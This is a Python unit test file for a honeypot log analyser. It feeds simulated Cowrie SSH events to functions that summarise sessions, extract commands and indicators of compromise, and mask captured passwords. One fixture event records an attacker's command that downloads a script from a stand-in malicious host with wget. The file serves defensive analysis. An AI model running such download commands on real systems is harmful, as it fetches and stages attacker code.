"""Real honeypot log analysis tests (offline — Cowrie JSON-lines)."""

from __future__ import annotations

import json
import os
import sys
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from brain import honeypot_integration as hp  # noqa: E402

_EVENTS = [
    {"eventid": "cowrie.session.connect", "src_ip": "203.0.113.5", "session": "s1",
     "timestamp": "2026-12-20T10:00:00Z"},
    {"eventid": "cowrie.login.failed", "src_ip": "203.0.113.5", "session": "s1",
     "username": "root", "password": "hunter2", "timestamp": "2026-12-20T10:00:01Z"},
    {"eventid": "cowrie.login.success", "src_ip": "203.0.113.5", "session": "s1",
     "username": "admin", "password": "admin", "timestamp": "2026-12-20T10:00:02Z"},
    {"eventid": "cowrie.command.input", "src_ip": "203.0.113.5", "session": "s1",
     "input": "uname -a", "timestamp": "2026-12-20T10:00:03Z"},
    {"eventid": "cowrie.command.input", "src_ip": "198.51.100.9", "session": "s2",
     "input": "wget http://evil.example/x.sh", "timestamp": "2026-12-20T10:01:00Z"},
]


class InfoTests(unittest.TestCase):
    def test_metadata(self):
        info = hp.honeypot_get_info()
        self.assertTrue(info["available"])
        for cap in info["capabilities"]:
            self.assertTrue(callable(getattr(hp, cap, None)), cap)


class SummarizeTests(unittest.TestCase):
    def test_summarize(self):
        out = hp.cowrie_summarize(_EVENTS)
        self.assertTrue(out["ok"])
        self.assertEqual(out["total_events"], 5)
        self.assertEqual(out["sessions"], 2)
        self.assertEqual(out["event_counts"]["cowrie.command.input"], 2)
        self.assertEqual(out["top_ips"][0]["ip"], "203.0.113.5")

    def test_summarize_jsonl_text(self):
        text = "\n".join(json.dumps(e) for e in _EVENTS)
        out = hp.cowrie_summarize(text)
        self.assertEqual(out["total_events"], 5)

    def test_login_attempts_password_masked(self):
        out = hp.cowrie_login_attempts(_EVENTS)
        self.assertEqual(out["count"], 2)
        for row in out["attempts"]:
            self.assertNotIn("password", row)
            self.assertTrue(row["password_present"])
        # raw password must never leak into response
        self.assertNotIn("hunter2", json.dumps(out))

    def test_commands(self):
        out = hp.cowrie_commands(_EVENTS)
        self.assertEqual(out["count"], 2)
        self.assertIn("uname -a", [c["command"] for c in out["commands"]])
        top = hp.cowrie_top_commands(_EVENTS)
        self.assertEqual(top["top_commands"][0]["count"], 1)

    def test_iocs(self):
        out = hp.cowrie_iocs(_EVENTS)
        self.assertEqual(out["ips"], ["198.51.100.9", "203.0.113.5"])
        self.assertIn("root", out["usernames"])

    def test_empty_source(self):
        out = hp.cowrie_summarize("")
        self.assertTrue(out["ok"])
        self.assertEqual(out["total_events"], 0)


if __name__ == "__main__":
    unittest.main(verbosity=2)
